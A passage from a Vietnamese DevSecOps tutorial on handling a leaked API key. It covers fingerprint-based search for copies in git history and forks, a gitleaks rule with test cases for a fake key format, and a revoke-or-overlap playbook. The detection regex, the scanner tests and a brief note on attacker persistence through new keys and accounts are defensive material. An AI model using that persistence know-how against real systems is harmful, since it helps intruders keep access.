<li>Vì vậy "tìm trên web không thấy gì" không chứng minh token chưa được dùng để kéo mã.</li></ul>
<p><strong>Xuất bằng chứng sớm:</strong> ngay trong ngày phát hiện, nhờ chủ tổ chức export audit log (gồm sự kiện Git nếu gói cho phép), cất ở nơi ít người đọc được, và ghi rõ phần nào không lấy được. Đợi quá một tuần là sự kiện Git của lúc lộ đã mất.</p></div>
<p>Nhật ký của chính bạn chỉ nên ghi <strong>mã khoá</strong> hoặc vân tay, không ghi giá trị. Ghi giá trị là biến log thành chỗ lộ mới. Đọc thêm cách lọc log ở <a href="/courses/log-tu-a-den-z">khoá Log từ A đến Z</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tôi xem log không thấy gì, vậy chưa ai dùng."</strong> Có thể log không được bật, đã bị xoay vòng, chỉ ghi lỗi chứ không ghi lượt thành công, hoặc kẻ lạ đi từ địa chỉ trông giống của bạn. Cách tránh: viết đúng điều bạn biết — "trong phần nhật ký từ giờ X tới giờ Y, không thấy nguồn lạ" — và nói rõ phần không nhìn được.</p></div>

<h3>Demo 5 (việc 5): viết lại lịch sử Git xong, khoá còn ở đâu?</h3>
<p>Để tìm bản sao mà không phải dán khoá vào chat hay dòng lệnh, ta tìm theo vân tay: rút mọi chuỗi đúng định dạng, băm từng cái, so với vân tay.</p>
<p>📄 <code>dso25/tim-ban-sao.mjs</code></p>
<pre><code class="language-javascript">// Tìm bản sao của MỘT khoá bằng dấu vân tay, không cần dán giá trị khoá vào đâu.
// Dùng: node tim-ban-sao.mjs &lt;vân tay 12 ký tự&gt; &lt;thư mục git hoặc tệp&gt;...
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { fingerprint } from './nha-cung-cap.mjs';

const PATTERN = /lfst_[0-9a-f]{36}/g; // định dạng khoá của dự án
const matches = (text, fp) =&gt; (text.match(PATTERN) ?? []).some((k) =&gt; fingerprint(k) === fp);

function inGit(dir, fp) {
  const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { encoding: 'utf8', maxBuffer: 64e6 });
  // MỌI object, kể cả object không còn nhánh nào trỏ tới
  const ids = git('cat-file', '--batch-all-objects', '--batch-check=%(objectname) %(objecttype)')
    .trim().split('&#92;n').map((l) =&gt; l.split(' ')).filter(([, type]) =&gt; type === 'blob' || type === 'commit');
  return ids.filter(([id, type]) =&gt; matches(git('cat-file', type, id), fp)).length;
}

export function search(fp, place) {
  if (fs.statSync(place).isDirectory()) return inGit(place, fp);
  return matches(fs.readFileSync(place, 'utf8'), fp) ? 1 : 0;
}

if (import.meta.filename === process.argv[1]) {
  const [fp, ...places] = process.argv.slice(2);
  for (const p of places) console.log(&#96;&#36;{p}: &#36;{search(fp, p)}&#96;);
}</code></pre>
<p>📄 <code>dso25/06-ban-sao.mjs</code> — dựng "máy chủ", đồng đội, fork và log CI; rồi chủ repo bỏ commit bẩn và force push.</p>
<pre><code class="language-javascript">// Viết lại lịch sử rồi force push: khoá còn nằm ở những đâu?
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { fingerprint } from './nha-cung-cap.mjs';
import { search } from './tim-ban-sao.mjs';

const root = path.resolve('tmp/dso25/copies');
fs.rmSync(root, { recursive: true, force: true });
fs.mkdirSync(root, { recursive: true });
const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
const git = (dir, ...a) =&gt; execFileSync('git', ['-C', path.join(root, dir), ...a], { env, encoding: 'utf8', stdio: 'pipe' });
const write = (f, text) =&gt; fs.writeFileSync(path.join(root, f), text);

const key = &#96;lfst_&#36;{crypto.randomBytes(18).toString('hex')}&#96;; // khoá GIẢ
const fp = fingerprint(key);

git('.', 'init', '-q', '--bare', '-b', 'main', 'server.git');
git('.', 'clone', '-q', 'server.git', 'author');
write('author/README.md', 'LabFlow&#92;n');
git('author', 'add', '.'); git('author', 'commit', '-qm', 'init'); git('author', 'push', '-q', 'origin', 'main');
write('author/backup.sh', &#96;./upload &#36;{key} backups/&#92;n&#96;);
git('author', 'add', '.'); git('author', 'commit', '-qm', 'add backup script'); git('author', 'push', '-q', 'origin', 'main');

// Trước khi ai kịp phát hiện: đồng đội kéo về, có người fork, CI in lệnh ra log
git('.', 'clone', '-q', 'server.git', 'teammate');
git('.', 'clone', '-q', '--bare', '--no-local', 'server.git', 'fork.git');
write('ci-job.log', &#96;+ ./upload &#36;{key} backups/&#92;n&#96;);

// Chủ repo "dọn": bỏ commit bẩn, làm lại, force push
git('author', 'reset', '-q', '--hard', 'HEAD~1');
write('author/backup.sh', './upload "$STORAGE_KEY" backups/&#92;n');
git('author', 'add', '.'); git('author', 'commit', '-qm', 'add backup script (no key)');
git('author', 'push', '-q', '--force', 'origin', 'main');
git('.', 'clone', '-q', '--no-local', 'server.git', 'fresh-clone');

console.log(&#96;khoá bị lộ có dấu vân tay &#36;{fp}&#96;);
console.log(&#96;git log -S trên bản clone mới: &#36;{git('fresh-clone', 'log', '--all', '--oneline', '-S', key).trim() || '(trống)'}&#92;n&#96;);
console.log('nơi tìm'.padEnd(38) + 'số bản sao');
const places = [
  ['bản clone MỚI sau khi dọn', 'fresh-clone'],
  ['kho trên máy chủ (mọi object)', 'server.git'],
  ['máy người dọn (reflog còn giữ)', 'author'],
  ['bản clone của đồng đội', 'teammate'],
  ['fork tạo trước khi dọn', 'fork.git'],
  ['log CI đã lưu', 'ci-job.log'],
];
for (const [label, p] of places) console.log(label.padEnd(38) + search(fp, path.join(root, p)));
fs.rmSync(root, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node dso25/06-ban-sao.mjs</code></pre>
<div class="out">khoá bị lộ có dấu vân tay 87883b13d3a0
git log -S trên bản clone mới: (trống)

nơi tìm                               số bản sao
bản clone MỚI sau khi dọn             0
kho trên máy chủ (mọi object)         1
máy người dọn (reflog còn giữ)        1
bản clone của đồng đội                1
fork tạo trước khi dọn                1
log CI đã lưu                         1</div>
<p>Bản clone mới sạch, <code>git log -S</code> trống. Nhìn từ đó, ai cũng tưởng xong. Nhưng khoá vẫn nằm ở năm nơi còn lại. Đây là mô phỏng bằng git thật trên đĩa; trên GitHub còn có thêm chỗ: tài liệu GitHub nói commit cũ vẫn có thể xem được qua mã băm trong bản lưu đệm, qua pull request tham chiếu tới nó, và trong các fork.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Bạn sửa được ngay</span><span class="lz-v">Tệp hiện tại, nhánh và tag của repo, reflog trên máy mình</span></div><div class="lz-layer"><span class="lz-k">Phải nhờ người khác</span><span class="lz-v">Clone của đồng đội, fork, bản lưu đệm và pull request trên máy chủ</span></div><div class="lz-layer"><span class="lz-k">Không lấy lại được</span><span class="lz-v">Bản đã bị tải về, ảnh chụp màn hình, email thông báo, máy quét của người lạ</span></div></div>
<p>Cũng theo tài liệu đó: bí mật đã thu hồi hoặc xoay rồi thì thường <strong>không cần</strong> viết lại lịch sử, và GitHub Support chỉ hỗ trợ gỡ khi rủi ro không giải quyết được bằng cách xoay. Viết lại vẫn đáng làm khi thứ lộ <em>không xoay được</em> (dữ liệu cá nhân, tài liệu của khách) hoặc hợp đồng yêu cầu. Khi đó làm theo <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a> và báo trước cho cả nhóm.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — dọn trước, xoay sau.</strong> Bạn mất cả buổi chạy <code>filter-repo</code>, hướng dẫn cả nhóm clone lại, trong khi khoá vẫn mở được cửa suốt buổi đó. Viết lại lịch sử còn có thể làm khó việc điều tra: commit gốc cho biết chính xác lộ gì, lúc nào. Cách tránh: thu hồi, ghi lại mã commit và giờ, đọc nhật ký, rồi mới quyết có dọn không.</p></div>

<h3>Rút quy tắc chặn mới</h3>
<p>Sự cố chỉ đóng khi trả lời được: <strong>vì sao nó lọt?</strong> Trong ví dụ này, khoá đi làm tham số vị trí (<code>./upload KHOÁ backups/</code>), không có chữ <code>key</code> hay <code>secret</code> bên cạnh, nên bộ quy tắc mặc định của gitleaks 8.30.1 không thấy. Khoá có tiền tố riêng <code>lfst_</code>, nên viết được quy tắc chính xác.</p>
<p>📄 <code>dso25/gitleaks.toml</code> — <code>useDefault</code> giữ quy tắc có sẵn; <code>entropy</code> (độ ngẫu nhiên của chuỗi) loại chỗ điền mẫu toàn số 0.</p>
<pre><code class="language-text">title = "LabFlow rules added after incidents"

[extend]
useDefault = true

# Sự cố tập dượt 07/12/2026: khoá kho tệp đi làm tham số vị trí, quy tắc mặc định không thấy
[[rules]]
id = "labflow-storage-key"
description = "LabFlow storage key"
regex = '''&#92;b(lfst_[0-9a-f]{36})&#92;b'''
secretGroup = 1
entropy = 3.0
keywords = ["lfst_"]</code></pre>
<p>📄 <code>dso25/07-quy-tac.mjs</code> — quy tắc cũng là mã, nên có test: ca phải bắt, ca phải bỏ qua, rồi quét lại lịch sử.</p>
<pre><code class="language-javascript">// Quy tắc mới phải có ca BẮT, ca BỎ QUA, rồi mới quét lại lịch sử.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync, execFileSync } from 'node:child_process';

const root = path.resolve('tmp/dso25/rule');
const config = path.join(import.meta.dirname, 'gitleaks.toml');
fs.rmSync(root, { recursive: true, force: true });
fs.mkdirSync(root, { recursive: true });
const fake = () =&gt; &#96;lfst_&#36;{crypto.randomBytes(18).toString('hex')}&#96;; // sinh lúc chạy, khoá GIẢ

function scan(mode, target, useNewRule) {
  const report = path.join(root, 'report.json');
  const r = spawnSync('gitleaks', [mode, target, '--no-banner', '--redact', '--log-level', 'error',
    '--report-format', 'json', '--report-path', report, ...(useNewRule ? ['--config', config] : [])], { encoding: 'utf8' });
  if (r.status !== 0 &amp;&amp; r.status !== 1) throw new Error(r.stderr);
  return JSON.parse(fs.readFileSync(report, 'utf8'));
}

// 1. Bộ ca thử của quy tắc
const cases = [
  ['bắt', 'tham số vị trí', &#96;./upload &#36;{fake()} backups/&#96;],
  ['bắt', 'trong JSON', &#96;{"s": "&#36;{fake()}"}&#96;],
  ['bắt', 'dán vào ghi chú', &#96;khoá cũ là &#36;{fake()} nhé&#96;],
  ['bỏ qua', 'biến môi trường', './upload "$STORAGE_KEY" backups/'],
  ['bỏ qua', 'chỗ điền mẫu', &#96;STORAGE_KEY=lfst_&#36;{'0'.repeat(36)}&#96;],
  ['bỏ qua', 'chỉ nhắc tiền tố', 'khoá của kho tệp bắt đầu bằng lfst_'],
];
console.log('mong đợi  ca'.padEnd(30) + 'mặc định  + quy tắc mới');
let failed = 0;
for (const [i, [want, name, text]] of cases.entries()) {
  const dir = path.join(root, &#96;case-&#36;{i}&#96;);
  fs.mkdirSync(dir);
  fs.writeFileSync(path.join(dir, 'sample.txt'), &#96;&#36;{text}&#92;n&#96;);
  const before = scan('dir', dir, false).length &gt; 0;
  const after = scan('dir', dir, true).length &gt; 0;
  if (after !== (want === 'bắt')) failed++;
  console.log(&#96;&#36;{want.padEnd(10)}&#36;{name.padEnd(20)}&#36;{(before ? 'bắt' : '-').padEnd(10)}&#36;{after ? 'bắt' : '-'}&#96;);
}
console.log(&#96;ca sai kỳ vọng: &#36;{failed}&#92;n&#96;);

// 2. Quét lại LỊCH SỬ bằng quy tắc mới: tìm "anh em" của khoá vừa lộ
const repo = path.join(root, 'repo');
const git = (...a) =&gt; execFileSync('git', ['-C', repo, '-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...a], { encoding: 'utf8' });
fs.mkdirSync(repo);
git('init', '-q', '-b', 'main');
const commit = (file, text, msg) =&gt; {
  fs.writeFileSync(path.join(repo, file), text);
  git('add', '.'); git('commit', '-qm', msg);
};
commit('seed.js', &#96;upload('&#36;{fake()}');&#92;n&#96;, 'seed demo data');   // khoá thứ hai, chưa ai biết
commit('seed.js', 'upload(process.env.STORAGE_KEY);&#92;n', 'use env');
commit('backup.sh', &#96;./upload &#36;{fake()} backups/&#92;n&#96;, 'add backup script'); // khoá vừa lộ

for (const [label, useNew] of [['mặc định', false], ['+ quy tắc mới', true]]) {
  const found = scan('git', repo, useNew);
  console.log(&#96;lịch sử, &#36;{label}: &#36;{found.length} phát hiện&#96;);
  for (const f of found.sort((a, b) =&gt; a.File.localeCompare(b.File))) {
    console.log(&#96;  &#36;{f.RuleID}  &#36;{f.File}:&#36;{f.StartLine}  commit "&#36;{f.Message}"&#96;);
  }
}
fs.rmSync(root, { recursive: true, force: true });
process.exitCode = failed ? 1 : 0;</code></pre>
<pre><code class="language-bash">node dso25/07-quy-tac.mjs</code></pre>
<div class="out">mong đợi  ca                  mặc định  + quy tắc mới
bắt       tham số vị trí      -         bắt
bắt       trong JSON          -         bắt
bắt       dán vào ghi chú     -         bắt
bỏ qua    biến môi trường     -         -
bỏ qua    chỗ điền mẫu        -         -
bỏ qua    chỉ nhắc tiền tố    -         -
ca sai kỳ vọng: 0

lịch sử, mặc định: 0 phát hiện
lịch sử, + quy tắc mới: 2 phát hiện
  labflow-storage-key  backup.sh:1  commit "add backup script"
  labflow-storage-key  seed.js:1  commit "seed demo data"</div>
<p>Phát hiện quan trọng nhất là dòng <code>seed.js</code>: một khoá thứ hai, lộ từ trước, chưa ai biết. Quy tắc mới phải được chạy lại trên <strong>toàn bộ lịch sử</strong>, và mỗi phát hiện lại đi qua đúng kịch bản này từ việc 1.</p>
<p><strong>Làm sao để gitleaks đọc được quy tắc?</strong> Để tệp trong <code>dso25/</code> thì nó không tự thấy. Chọn một trong hai cách: đặt thành <code>.gitleaks.toml</code> ở <strong>gốc repo</strong> (gitleaks tự nạp khi quét repo đó), hoặc để chỗ khác và truyền <code>--config đường/dẫn</code> ở <strong>cả hook lẫn CI</strong>. Quên một nơi thì nơi đó vẫn quét bằng bộ quy tắc cũ.</p>
<pre><code class="language-bash"><span class="tok-comment"># cách 1: tệp ở gốc repo (chạy từ gốc repo, khi repo CHƯA có tệp này)</span>
cp dso25/gitleaks.toml .gitleaks.toml
gitleaks git .
<span class="tok-comment"># cách 2: tệp ở nơi khác, ví dụ security/gitleaks.toml</span>
gitleaks git --staged --config security/gitleaks.toml .   <span class="tok-comment"># trong hook</span>
gitleaks git --config security/gitleaks.toml .            <span class="tok-comment"># trong CI, quét lịch sử</span></code></pre>
<p><code>--config</code> và biến môi trường <code>GITLEAKS_CONFIG</code>, <code>GITLEAKS_CONFIG_TOML</code> được ưu tiên hơn tệp ở gốc repo, nên kiểm xem CI có đang đặt chúng không. Nếu repo đã có <code>.gitleaks.toml</code> thì thêm quy tắc vào tệp đó, đừng chép đè. Kiểm bằng cách commit thử một khoá giả trên nhánh thử: hook phải chặn và job CI phải đỏ.</p>
<p>Sau đó đưa quy tắc vào đúng ba chỗ đã dựng: hook ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">bài 2.2</a>, job CI và lượt quét lịch sử ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">bài 2.3</a>, mẫu tuỳ chỉnh ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">bài 2.4</a> nếu repo có tính năng đó. Không phải lúc nào cách chặn cũng là regex:</p>
<table><thead><tr><th>Vì sao lọt</th><th>Cách chặn</th></tr></thead><tbody>
<tr><td>Máy quét không có mẫu</td><td>Thêm quy tắc có ca thử; đặt khoá tự phát hành có tiền tố riêng</td></tr>
<tr><td>Người dùng <code>--no-verify</code></td><td>Cổng ở CI hoặc máy chủ, không chỉ hook cá nhân</td></tr>
<tr><td>Khoá in ra log CI</td><td>Bỏ lệnh in, tách bí mật khỏi job không cần</td></tr>
<tr><td>Script cần khoá dạng tham số</td><td>Cho script đọc biến môi trường hoặc stdin</td></tr>
<tr><td>Máy dev cầm khoá production</td><td>Cấp khoá thử riêng, quyền hẹp</td></tr>
</tbody></table>
<p>Buổi nhìn lại nên theo kiểu <strong>blameless</strong> (không đổ lỗi): hỏi "hệ thống cho phép lỗi này bằng cách nào", không hỏi "ai ngu". Người bị trách sẽ giấu lần sau.</p>

<h3>Viết kịch bản sẵn: sổ bí mật</h3>
<p>Lúc sự cố không ai nghĩ rõ. Hãy viết sẵn một <strong>playbook</strong> (kịch bản xử lý) khi đang bình tĩnh. Giống sơ đồ thoát hiểm dán sẵn trên tường.</p>
<p>📄 <code>dso25/so-bi-mat.yml</code> — chỉ có tên và cách xử lý, <strong>không có giá trị</strong>. Mục cuối cố ý thiếu.</p>
<pre><code class="language-yaml"># Sổ bí mật của LabFlow: CHỈ ghi tên và cách xử lý, không bao giờ ghi giá trị
secrets:
  - name: STORAGE_KEY
    owner: backend-lead
    blast_radius: đọc, ghi, xoá tệp người dùng
    order: revoke-first
    revoke_at: trang quản lý khoá của nhà cung cấp kho tệp
    consumers: [backend]
    usage_log: nhật ký truy cập của nhà cung cấp, lọc theo mã khoá
    extra: kiểm tệp bị thêm, sửa, xoá trong cửa sổ lộ
  - name: REDIS_PASSWORD
    owner: devops
    blast_radius: đọc, sửa phiên đăng nhập và hàng đợi
    order: revoke-first
    revoke_at: ACL SETUSER trên máy chủ Redis (gỡ mật khẩu cũ, rồi lưu bền)
    consumers: [backend, worker]
    usage_log: nhật ký mạng; ACL LOG chỉ ghi lượt bị từ chối
    cut_sessions: CLIENT KILL USER app để cắt phiên đang mở
    extra: coi dữ liệu phiên đăng nhập là đã bị đọc; tìm khoá/job lạ trong Redis
  - name: JWT_SECRET
    owner: backend-lead
    blast_radius: tự ký token của bất kỳ ai, kể cả admin
    order: revoke-first
    revoke_at: vòng khoá trong cấu hình backend
    consumers: [backend]
    usage_log: nhật ký ứng dụng, hành động của tài khoản quyền cao
    extra: không giữ khoá cũ trong thời gian chuyển tiếp; mọi người đăng nhập lại
  - name: DEPLOY_SSH_KEY
    owner: devops
    blast_radius: đăng nhập máy chủ với quyền của user deploy
    order: overlap
    revoke_at: authorized_keys của user deploy trên máy chủ
    consumers: [script deploy]
    cut_sessions: ghi bằng chứng (who, ss -tnp, log sshd), cắt phiên sshd của user deploy, chừa phiên quản trị của mình
    usage_log: nhật ký sshd trên máy chủ
    extra: tìm khoá lạ, cron lạ, tiến trình lạ
  - name: SMTP_PASSWORD
    blast_radius: gửi thư giả mạo bằng tên dự án
    order: revoke-first
    revoke_at: trang cài đặt của dịch vụ gửi thư
    consumers: [backend]</code></pre>
<p>📄 <code>dso25/kich-ban.mjs</code> — soát sổ, và in kế hoạch giờ đầu cho một bí mật:</p>
<pre><code class="language-javascript">// Dùng: node kich-ban.mjs check            (soát sổ còn thiếu gì)
//       node kich-ban.mjs TEN_BI_MAT HH:MM  (in kế hoạch giờ đầu)
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

const book = yaml.load(fs.readFileSync(path.join(import.meta.dirname, 'so-bi-mat.yml'), 'utf8')).secrets;
const REQUIRED = ['owner', 'blast_radius', 'order', 'revoke_at', 'consumers', 'usage_log'];
const [cmd, start] = process.argv.slice(2);

if (cmd === 'check') {
  let bad = 0;
  for (const s of book) {
    const missing = REQUIRED.filter((f) =&gt; !s[f]);
    if (missing.length) bad++;
    console.log(&#96;&#36;{s.name.padEnd(16)}&#36;{missing.length ? &#96;THIẾU: &#36;{missing.join(', ')}&#96; : 'đủ'}&#96;);
  }
  console.log(&#96;&#36;{bad} bí mật chưa có kịch bản đủ&#96;);
  process.exitCode = bad ? 1 : 0;
} else {
  const s = book.find((x) =&gt; x.name === cmd);
  if (!s) throw new Error(&#96;không có &#36;{cmd} trong sổ&#96;);
  const [h, m] = start.split(':').map(Number);
  const at = (plus) =&gt; { const t = h * 60 + m + plus; return &#96;&#36;{String(Math.floor(t / 60) % 24).padStart(2, '0')}:&#36;{String(t % 60).padStart(2, '0')}&#96;; };
  const revoke = &#96;THU HỒI khoá cũ tại: &#36;{s.revoke_at}&#36;{s.cut_sessions ? &#96;; rồi &#36;{s.cut_sessions}&#96; : ''}&#96;;
  const check = 'khoá cũ bị từ chối, ứng dụng chạy bằng khoá mới';
  // chồng khoá: khoá mới phải được thử ĐẠT trước khi đụng tới khoá cũ
  const steps = s.order === 'revoke-first'
    ? [revoke, &#96;cấp khoá mới, nạp lại: &#36;{s.consumers.join(', ')}&#96;, &#96;thử: &#36;{check}&#96;]
    : [&#96;cấp khoá mới, nạp vào: &#36;{s.consumers.join(', ')}&#96;, 'thử đăng nhập/gọi bằng khoá mới; ĐẠT mới đi tiếp',
      &#96;&#36;{revoke}; thử: &#36;{check}&#96;];
  console.log(&#96;SỰ CỐ LỘ &#36;{s.name}: chủ &#36;{s.owner}; thiệt hại có thể: &#36;{s.blast_radius}&#96;);
  const plan = [
    [0, 'báo chủ bí mật, mở kênh sự cố, bắt đầu ghi mốc giờ'],
    [5, steps[0]],
    [10, steps[1]],
    [20, steps[2]],
    [25, &#96;đọc: &#36;{s.usage_log}&#96;],
    [45, s.extra ?? 'tìm thêm dấu vết ngoài nhật ký'],
    [55, 'báo cáo ngắn: đã làm gì, còn chưa biết gì; hẹn việc dọn và quy tắc chặn'],
  ];
  for (const [plus, text] of plan) console.log(&#96;  &#36;{at(plus)}  &#36;{text}&#96;);
}</code></pre>
<p>📄 <code>dso25/08-so-bi-mat.mjs</code></p>
<pre><code class="language-javascript">// Chạy ba lệnh của kich-ban.mjs và in mã thoát
import { spawnSync } from 'node:child_process';
for (const args of [['check'], ['STORAGE_KEY', '11:10'], ['DEPLOY_SSH_KEY', '11:10']]) {
  const r = spawnSync('node', [&#96;&#36;{import.meta.dirname}/kich-ban.mjs&#96;, ...args], { encoding: 'utf8' });
  console.log(&#96;$ node kich-ban.mjs &#36;{args.join(' ')}&#96;);
  process.stdout.write(r.stdout + r.stderr);
  console.log(&#96;(mã thoát &#36;{r.status})&#92;n&#96;);
}</code></pre>
<pre><code class="language-bash">node dso25/08-so-bi-mat.mjs</code></pre>
<div class="out">$ node kich-ban.mjs check
STORAGE_KEY     đủ
REDIS_PASSWORD  đủ
JWT_SECRET      đủ
DEPLOY_SSH_KEY  đủ
SMTP_PASSWORD   THIẾU: owner, usage_log
1 bí mật chưa có kịch bản đủ
(mã thoát 1)

$ node kich-ban.mjs STORAGE_KEY 11:10
SỰ CỐ LỘ STORAGE_KEY: chủ backend-lead; thiệt hại có thể: đọc, ghi, xoá tệp người dùng
  11:10  báo chủ bí mật, mở kênh sự cố, bắt đầu ghi mốc giờ
  11:15  THU HỒI khoá cũ tại: trang quản lý khoá của nhà cung cấp kho tệp
  11:20  cấp khoá mới, nạp lại: backend
  11:30  thử: khoá cũ bị từ chối, ứng dụng chạy bằng khoá mới
  11:35  đọc: nhật ký truy cập của nhà cung cấp, lọc theo mã khoá
  11:55  kiểm tệp bị thêm, sửa, xoá trong cửa sổ lộ
  12:05  báo cáo ngắn: đã làm gì, còn chưa biết gì; hẹn việc dọn và quy tắc chặn
(mã thoát 0)

$ node kich-ban.mjs DEPLOY_SSH_KEY 11:10
SỰ CỐ LỘ DEPLOY_SSH_KEY: chủ devops; thiệt hại có thể: đăng nhập máy chủ với quyền của user deploy
  11:10  báo chủ bí mật, mở kênh sự cố, bắt đầu ghi mốc giờ
  11:15  cấp khoá mới, nạp vào: script deploy
  11:20  thử đăng nhập/gọi bằng khoá mới; ĐẠT mới đi tiếp
  11:30  THU HỒI khoá cũ tại: authorized_keys của user deploy trên máy chủ; rồi ghi bằng chứng (who, ss -tnp, log sshd), cắt phiên sshd của user deploy, chừa phiên quản trị của mình; thử: khoá cũ bị từ chối, ứng dụng chạy bằng khoá mới
  11:35  đọc: nhật ký sshd trên máy chủ
  11:55  tìm khoá lạ, cron lạ, tiến trình lạ
  12:05  báo cáo ngắn: đã làm gì, còn chưa biết gì; hẹn việc dọn và quy tắc chặn
(mã thoát 0)
</div>
<p>So hai kế hoạch. <code>STORAGE_KEY</code> là thu hồi trước: cắt khoá cũ ở phút 5, rồi mới cấp mới và thử. <code>DEPLOY_SSH_KEY</code> là chồng khoá: phút 5 thêm khoá mới, phút 10 <strong>đăng nhập thử bằng khoá mới và chỉ đi tiếp khi đạt</strong>, phút 20 mới gỡ khoá cũ, cắt phiên đang mở rồi kiểm khoá cũ bị từ chối. Nếu bước thử ở phút 10 hỏng, dừng lại sửa; khoá cũ vẫn còn nên bạn chưa bị khoá ngoài. Trong lúc đó kẻ lạ cũng còn quyền, nên phải canh nhật ký.</p>
<p>Các mốc phút trong kế hoạch là <strong>giả định để tập</strong>, không phải chuẩn của ngành. Đội của bạn tự đặt hạn theo mức thiệt hại. Chạy <code>check</code> trong CI thì bí mật mới thêm mà chưa có chủ sẽ làm đỏ.</p>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Nếu repo riêng tư?</strong> Ít người đọc hơn, nhưng vẫn là lộ: mọi người có quyền đọc, mọi máy đã clone, mọi tích hợp bên thứ ba. Vẫn thu hồi.</li>
<li><strong>Nếu chưa kịp push?</strong> Khoá chỉ nằm trên máy bạn: bỏ khỏi commit là đủ (<a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">bài 2.4</a>), miễn là bạn chắc nó chưa đi đâu khác.</li>
<li><strong>Nếu lộ lúc nửa đêm và chủ khoá không trả lời?</strong> Playbook phải ghi người dự phòng và ai được quyền thu hồi thay.</li>
<li><strong>Nếu không thu hồi được (khoá cứng trong thiết bị IoT)?</strong> Đó là lỗi thiết kế. Trước mắt hạ quyền, chặn ở phía máy chủ; lâu dài cấp mỗi thiết bị một khoá riêng để thu hồi từng cái.</li>
<li><strong>Nếu có người nhắn "tôi nhặt được khoá của bạn, trả tiền đi"?</strong> Thu hồi ngay, giữ tin nhắn làm bằng chứng, chuyển cho người phụ trách. Không tự thương lượng.</li>
</ul>
<p><strong>Góc kẻ xấu:</strong> người cầm được khoá có thể dùng nó để tạo thêm cửa riêng: tài khoản mới, khoá API mới, dòng mới trong <code>authorized_keys</code>. Khi đó thu hồi khoá bị lộ không đủ. Vì vậy câu "đã tạo gì mới trong cửa sổ lộ?" luôn nằm trong việc đọc nhật ký.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Có quy trình sự cố viết sẵn và một kênh báo. Tuần đầu ở dự án, hãy hỏi: "Nếu em thấy một khoá bị lộ thì báo ai, ở đâu?"</li>
<li>Dự án outsourcing: khoá thường là <strong>của khách</strong>. Bạn không tự đổi; bạn báo trưởng nhóm, họ báo khách theo thời hạn trong hợp đồng hoặc checklist bảo mật.</li>
<li>Giảm số khoá sống lâu: đăng nhập cloud bằng OIDC (danh tính tạm cấp cho từng lần chạy, xem <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3</a>), khoá ngắn hạn, trình quản lý bí mật có nhật ký ai đã đọc.</li>
<li>Đo thời gian từ lúc lộ tới lúc phát hiện, và từ lúc phát hiện tới lúc thu hồi. Hai số đó cho biết nên đầu tư vào quét hay vào quy trình.</li>
<li>Phiếu sự cố đóng khi có: bằng chứng khoá cũ bị từ chối, kết luận nhật ký (kèm phần chưa biết), việc chặn tái diễn có người nhận. Đây cũng là bằng chứng cho kiểm toán của khách.</li>
<li>Diễn tập: cố ý "làm lộ" một khoá thử, bấm giờ xem đội mất bao lâu để thu hồi. Học quy trình ứng cứu rộng hơn ở <a href="/courses/incident-response">khoá Incident Response</a> (đang soạn, sẽ học kỹ ở đó).</li>
</ul>

<h3>cuongthai.com hôm nay, và khi nào một VPS + script vẫn đủ</h3>
<div class="note-ct"><p>cuongthai.com giữ bí mật trong tệp env trên VPS, deploy bằng <code>deploy-nha.sh</code>. Ngày 10/10/2026, việc chạy test/dev trên máy cá nhân với khoá R2 thật làm rác test lên bucket production. Đó không phải vụ lộ khoá, nhưng cho thấy khoá thật đang nằm ở nhiều hơn một máy: khi lập sổ bí mật, cột "ai đang giữ" phải tính cả máy dev.</p></div>
<p>Với một người vận hành một VPS, chưa cần phần mềm quản lý sự cố hay trình quản lý bí mật riêng. Đủ dùng (đề xuất, không khẳng định đã làm): một tệp sổ bí mật không chứa giá trị, một script đổi biến trong env, danh sách đường dẫn trang thu hồi của từng nhà cung cấp, và một lần diễn tập đổi khoá R2 lúc vắng người dùng. Đáng đầu tư hơn khi có nhiều người cùng đọc bí mật, nhiều máy, hoặc khách hàng đòi biết ai đã đọc khoá nào.</p>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>(Intern/Fresher) "Em lỡ push một khoá API lên GitHub. Làm gì, theo thứ tự?"</strong> Trả lời mẫu: báo người phụ trách; thu hồi hoặc xoay khoá; kiểm khoá cũ bị từ chối và app chạy khoá mới; đọc nhật ký từ lúc push; dọn nếu cần; thêm quy tắc chặn. <em>Đào sâu:</em> vì sao không xoá commit trước? (Bản sao đã có thể tồn tại, và trong lúc dọn khoá vẫn dùng được.) <em>Hay sai:</em> mở đầu bằng <code>git filter-repo</code> hoặc "chuyển repo sang private".</p>
<p><strong>(1–2 năm) "Đổi mật khẩu CSDL rồi, kẻ tấn công còn làm gì được không?"</strong> Trả lời mẫu: phiên đã mở vẫn sống, phải ghi lại rồi cắt; kiểm role, hàm, job mới được tạo; xem log trong cửa sổ lộ. <em>Đào sâu:</em> làm sao xoay mà ít gián đoạn? (Hai role đăng nhập cùng quyền, chuyển dần; khi đã lộ thì vẫn ưu tiên cắt.) <em>Hay sai:</em> coi đổi mật khẩu là kết thúc.</p>
